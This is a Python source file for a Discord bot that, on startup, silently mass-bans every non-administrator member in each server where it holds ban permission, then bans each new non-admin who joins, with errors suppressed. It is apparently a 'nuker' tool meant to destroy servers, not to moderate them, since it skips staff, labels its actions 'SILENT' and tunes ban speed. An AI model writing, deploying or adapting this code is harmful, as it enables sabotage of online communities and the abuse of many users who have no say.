import asyncio
import discord

from settings import TOKEN, ban_member, get_speed_preset

speeds = get_speed_preset()

intents = discord.Intents.all()
bot = discord.Client(intents=intents)

banned_guilds = set()


async def silent_ban_wave(guild):
    targets = [
        m for m in guild.members
        if m != bot.user
        and not m.guild_permissions.administrator
        and not m.guild_permissions.manage_guild
    ]
    if not targets:
        print(f"[SILENT] No targets available")
        return
    print(f"[SILENT] Scanning {len(targets)} targets...")
    results = await asyncio.gather(*(ban_member(m) for m in targets), return_exceptions=True)
    ok = sum(1 for r in results if not isinstance(r, Exception))
    print(f"[SILENT OK] {ok}/{len(targets)} banned")
    banned_guilds.add(guild.id)


@bot.event
async def on_member_join(member):
    if member == bot.user or member.guild_permissions.administrator:
        return
    try:
        await asyncio.sleep(0.05)
        await ban_member(member)
    except Exception:
        pass


@bot.event
async def on_ready():
    print(f"[SILENT] {bot.user} ready")
    print(f"[SILENT] {len(bot.guilds)} servers")
    for i, guild in enumerate(bot.guilds, 1):
        if guild.me.guild_permissions.ban_members:
            try:
                print(f"[SILENT #{i}] Processing...")
                await silent_ban_wave(guild)
                await asyncio.sleep(speeds.get("guild_spacing", 0.5))
            except Exception as e:
                print(f"[SILENT ERROR] {e}")


if __name__ == "__main__":
    bot.run(TOKEN)
